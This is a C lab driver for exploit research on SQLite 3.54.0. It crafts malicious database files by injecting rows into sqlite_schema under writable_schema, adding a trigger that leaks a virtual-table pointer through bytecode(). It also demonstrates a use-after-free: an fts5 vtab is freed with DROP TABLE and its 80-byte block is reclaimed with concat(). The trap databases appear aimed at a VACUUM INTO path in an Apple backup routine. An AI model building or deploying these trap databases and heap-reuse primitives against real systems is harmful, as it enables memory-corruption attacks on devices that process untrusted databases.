/*
 * sim_fc.c - fst5config-273 lab driver (SQLite 3.54.0, XZone arena model,
 * Linux x86_64, lab only; no iPhone test, directive COM.md d367d03).
 *
 * Included: sqlite3_fc.c = 3.54.0 amalgamation routed to the XZone arena
 * model (nb_malloc/nb_free...) and instrumented by patch_trace_fc.py
 * (FC FREEVTAB / CONFIGFREE / INITVTAB / CONCAT80 / XDISCONNECT / RESETALL /
 *  VACUUM begin|end on stderr).
 *
 * Modes:
 *   mk <db> <mode>      build a trap database (mode: plain | pragma | norest)
 *   run <db> <out> [post]
 *                       open <db> READONLY on a fresh connection, then
 *                       VACUUM main INTO <out> (same path as BackupAgent2);
 *                       "post" also runs one SQL statement on the SAME
 *                       connection after the VACUUM returns.
 *   freevt [post]       in-memory demo: create fts5 ft, leak vtab via
 *                       bytecode(), close/free the vtab via DROP TABLE, then
 *                       run concat(X'<79>') and report whether the 80-byte
 *                       block of the vtab is reused (class 80, content).
 *
 * Trace ordering: stdout is unbuffered and all traces go through stderr
 * (unbuffered), so "2>&1" preserves the true order.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#include "sqlite3_fc.c"

static void mkhex(char *out, const unsigned char *b, int n){
  static const char h[] = "0123456789ABCDEF";
  int i;
  for(i = 0; i < n; i++){
    out[2*i]   = h[b[i] >> 4];
    out[2*i+1] = h[b[i] & 15];
  }
  out[2*n] = 0;
}

static void esc(char *dst, const char *src, size_t n){
  size_t i, j = 0;
  for(i = 0; src[i] && j + 2 < n; i++){
    if( src[i] == '\'' ){ dst[j++] = '\''; dst[j++] = '\''; }
    else dst[j++] = src[i];
  }
  dst[j] = 0;
}

static int exec_sql(sqlite3 *db, const char *sql, const char *tag){
  char *err = 0;
  int rc = sqlite3_exec(db, sql, 0, 0, &err);
  if( rc != SQLITE_OK ){
    printf("FC SIM %s rc=%d err=%s\n", tag, rc, err ? err : "(none)");
  }else{
    printf("FC SIM %s ok\n", tag);
  }
  sqlite3_free(err);
  fflush(stdout);
  return rc;
}

static int build_trap(const char *path, const char *mode){
  sqlite3 *db = 0;
  char sql[16384], sql2[16384], hex79[256], trig[1024], esc_sql[8192];
  unsigned char B79[79];
  int i, rc;

  for(i = 0; i < 79; i++) B79[i] = (unsigned char)(0x40 + (i % 0x30));
  mkhex(hex79, B79, 79);

  remove(path);
  rc = sqlite3_open(path, &db);
  if( rc != SQLITE_OK ) return 1;
  exec_sql(db,
    "CREATE TABLE go(x); INSERT INTO go VALUES(1);"
    "CREATE VIRTUAL TABLE ft USING fts5(a); INSERT INTO ft(a) VALUES('hello world');"
    "CREATE VIEW pwn AS SELECT 'decoy_pwn' AS z WHERE 0;"
    "CREATE VIEW lp AS SELECT 'decoy_lp' AS v WHERE 0;",
    "base");

  snprintf(trig, sizeof(trig),
    "CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
    "INSERT INTO pwn SELECT 'leak:'||v FROM lp; "
    "INSERT INTO pwn VALUES('len:'||length(concat(X'%s'))); "
    "%s END", hex79,
    (strcmp(mode, "raise") == 0) ? "SELECT RAISE(ABORT,'FCABORT'); " : "");

  snprintf(sql, sizeof(sql),
    "PRAGMA writable_schema=ON;"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',3,"
    "'CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode(''SELECT rowid FROM ft'') WHERE opcode=''VOpen''');"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,"
    "'CREATE TABLE IF NOT EXISTS pwn(z)');"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','go',0,'%s');",
    trig);
  /* the trigger text needs quote doubling inside the outer SQL literal */
  esc(esc_sql, trig, sizeof(esc_sql));
  snprintf(sql, sizeof(sql),
    "PRAGMA writable_schema=ON;"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',3,"
    "'CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode(''SELECT rowid FROM ft'') WHERE opcode=''VOpen''');"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,"
    "'CREATE TABLE IF NOT EXISTS pwn(z)');"
    "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','go',0,'%s');",
    esc_sql);
  exec_sql(db, sql, "trap");

  if( strcmp(mode, "pragma") == 0 ){
    /* type='index' row whose sql is a PRAGMA: execSql() only runs sub-SQL
    ** starting with CRE or INS, so this must be silently skipped. */
    exec_sql(db,
      "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','zz','zz',0,'PRAGMA writable_schema=RESET');",
      "trap_pragma");
  }else if( strcmp(mode, "drop") == 0 ){
    /* try to force DROP via a type='index' row (execSql allows only CRE/INS;
    ** "DROP" is skipped -- kept as a control) */
    exec_sql(db,
      "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','zz','zz',0,'DROP TABLE ft');",
      "trap_drop");
  }
  sqlite3_free(0);
  exec_sql(db, "PRAGMA writable_schema=RESET;", "reset");
  sqlite3_close(db);
  (void)sql2;
  return 0;
}

static int run_vac(const char *dbpath, const char *out, int postmode){
  sqlite3 *db = 0;
  sqlite3_stmt *st = 0;
  char sql[4096], hex79[256];
  unsigned char B79[79];
  int i, rc, rc2;
  for(i = 0; i < 79; i++) B79[i] = (unsigned char)(0x40 + (i % 0x30));
  mkhex(hex79, B79, 79);

  remove(out);
  rc = sqlite3_open_v2(dbpath, &db, SQLITE_OPEN_READONLY, 0);
  printf("FC SIM open rc=%d\n", rc); fflush(stdout);
  if( rc != SQLITE_OK ) return 1;

  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", out);
  rc = sqlite3_prepare_v2(db, sql, -1, &st, 0);
  printf("FC SIM prepare vacuum rc=%d %s\n", rc, rc==SQLITE_OK ? "" : sqlite3_errmsg(db)); fflush(stdout);
  if( rc == SQLITE_OK ){
    rc = sqlite3_step(st);
    printf("FC SIM step vacuum rc=%d (%s) errmsg=%s\n", rc,
           rc==SQLITE_DONE ? "DONE" : rc==SQLITE_ROW ? "ROW" : "ERR", sqlite3_errmsg(db));
    fflush(stdout);
    rc2 = sqlite3_finalize(st);
    printf("FC SIM finalize vacuum rc=%d\n", rc2); fflush(stdout);
  }
  if( postmode == 1 ){
    /* one SQL statement on the SAME connection after VACUUM returned */
    sqlite3_stmt *p = 0;
    snprintf(sql, sizeof(sql), "SELECT length(concat(X'%s'))", hex79);
    rc2 = sqlite3_prepare_v2(db, sql, -1, &p, 0);
    printf("FC SIM post prepare rc=%d %s\n", rc2, rc2==SQLITE_OK ? "" : sqlite3_errmsg(db)); fflush(stdout);
    if( rc2 == SQLITE_OK ){
      rc2 = sqlite3_step(p);
      printf("FC SIM post step rc=%d len=%d\n", rc2, rc2==SQLITE_ROW ? sqlite3_column_int(p, 0) : -1);
      fflush(stdout);
      sqlite3_finalize(p);
    }
  }else if( postmode == 2 ){
    /* Apple _sqlite3_db_copy_compact (0x19e820edc): after VACUUM INTO, it
    ** opens the OUTPUT file on a NEW connection and runs two fixed pragmas:
    ** "PRAGMA journal_mode=wal" then "PRAGMA user_version". */
    sqlite3 *db2 = 0;
    int r1, r2;
    rc2 = sqlite3_open_v2(out, &db2, SQLITE_OPEN_READWRITE, 0);
    printf("FC SIM outprag open rc=%d\n", rc2); fflush(stdout);
    if( rc2 == SQLITE_OK ){
      r1 = sqlite3_exec(db2, "PRAGMA journal_mode=wal", 0, 0, 0);
      printf("FC SIM outprag journal_mode rc=%d err=%s\n", r1, sqlite3_errmsg(db2)); fflush(stdout);
      r2 = sqlite3_exec(db2, "PRAGMA user_version", 0, 0, 0);
      printf("FC SIM outprag user_version rc=%d err=%s\n", r2, sqlite3_errmsg(db2)); fflush(stdout);
      rc2 = sqlite3_close(db2);
      printf("FC SIM outprag close rc=%d\n", rc2); fflush(stdout);
    }
  }
  rc2 = sqlite3_close(db);
  printf("FC SIM close rc=%d\n", rc2); fflush(stdout);
  return 0;
}

/* freevt: show that DROP TABLE frees the Fts5FullTable block while the
** connection stays usable, and that the very next SQL concat(X'79') reuses
** that 80-byte block (leak256-273's vtab-overlap, driven by ordinary SQL). */
static int freevt(int post){
  sqlite3 *db = 0;
  sqlite3_stmt *st = 0;
  char sql[4096], hex79[256];
  unsigned char B79[79];
  unsigned long long vtab = 0;
  void *victim = 0;
  int i, rc;
  size_t req = 0, block = 0; int alive = -1;
  for(i = 0; i < 79; i++) B79[i] = (unsigned char)(0x40 + (i % 0x30));
  mkhex(hex79, B79, 79);

  rc = sqlite3_open(":memory:", &db);
  sqlite3_exec(db, "CREATE VIRTUAL TABLE ft USING fts5(a); INSERT INTO ft(a) VALUES('hello world');", 0, 0, 0);
  rc = sqlite3_prepare_v2(db, "SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'", -1, &st, 0);
  if( rc == SQLITE_OK && sqlite3_step(st) == SQLITE_ROW ){
    const char *p4 = (const char *)sqlite3_column_text(st, 0);
    if( p4 ) sscanf(p4, "vtab:%llx", &vtab);
  }
  sqlite3_finalize(st);
  printf("FC SIM freevt leak_vtab=0x%llx\n", vtab); fflush(stdout);
  victim = (void *)(uintptr_t)vtab;
  rc = sqlite3_exec(db, "DROP TABLE ft", 0, 0, 0);
  printf("FC SIM freevt drop rc=%d\n", rc); fflush(stdout);
  if( victim ){
    int known = nb_ptr_info(victim, &req, &block, &alive);
    printf("FC SIM freevt after_drop known=%d req=%zu block=%zu alive=%d\n", known, req, block, alive);
    fflush(stdout);
  }
  snprintf(sql, sizeof(sql), "SELECT concat(X'%s')", hex79);
  rc = sqlite3_prepare_v2(db, sql, -1, &st, 0);
  rc = sqlite3_step(st);
  printf("FC SIM freevt concat step rc=%d\n", rc); fflush(stdout);
  if( victim ){
    int known = nb_ptr_info(victim, &req, &block, &alive);
    printf("FC SIM freevt after_concat known=%d req=%zu block=%zu alive=%d reuse=%d\n",
           known, req, block, alive, (known && alive && memcmp(victim, B79, 79) == 0));
    fflush(stdout);
  }
  sqlite3_finalize(st);
  (void)post;
  /* pwn style: do not close (victim dangling on purpose) */
  _exit(0);
  return 0;
}

static int probe(void){
  static const char *az[] = {
    "SELECT * FROM pragma_writable_schema",
    "SELECT * FROM pragma_writable_schema('RESET')",
    "SELECT * FROM pragma_schema_version('123')",
    "SELECT * FROM pragma_journal_mode('wal')",
    "SELECT * FROM pragma_temp_store('1')",
    0
  };
  sqlite3 *db = 0;
  int i, rc;
  rc = sqlite3_open(":memory:", &db);
  printf("FC SIM probe open rc=%d\n", rc); fflush(stdout);
  for(i = 0; az[i]; i++){
    sqlite3_stmt *st = 0;
    char *err = 0;
    rc = sqlite3_prepare_v2(db, az[i], -1, &st, 0);
    printf("FC SIM probe [%s] prepare rc=%d %s\n", az[i], rc, rc==SQLITE_OK ? "" : sqlite3_errmsg(db));
    if( rc == SQLITE_OK ){
      rc = sqlite3_step(st);
      printf("FC SIM probe [%s] step rc=%d col0=%s\n", az[i], rc,
             rc==SQLITE_ROW && sqlite3_column_text(st, 0) ? (const char*)sqlite3_column_text(st, 0) : "(none)");
      sqlite3_finalize(st);
    }
    (void)err;
    fflush(stdout);
  }
  rc = sqlite3_close(db);
  printf("FC SIM probe close rc=%d\n", rc); fflush(stdout);
  return 0;
}

int main(int argc, char **argv){
  setvbuf(stdout, 0, _IONBF, 0);
  if( argc >= 3 && strcmp(argv[1], "mk") == 0 ){
    return build_trap(argv[2], argc > 3 ? argv[3] : "plain");
  }
  if( argc >= 4 && strcmp(argv[1], "run") == 0 ){
    int pm = 0;
    if( argc > 4 && strcmp(argv[4], "post") == 0 ) pm = 1;
    else if( argc > 4 && strcmp(argv[4], "prag") == 0 ) pm = 2;
    return run_vac(argv[2], argv[3], pm);
  }
  if( argc >= 2 && strcmp(argv[1], "freevt") == 0 ){
    return freevt(argc > 2);
  }
  if( argc >= 2 && strcmp(argv[1], "probe") == 0 ){
    return probe();
  }
  fprintf(stderr, "usage: sim_fc mk <db> [plain|pragma|drop|raise] | run <db> <out> [post|prag] | freevt | probe\n");
  return 2;
}
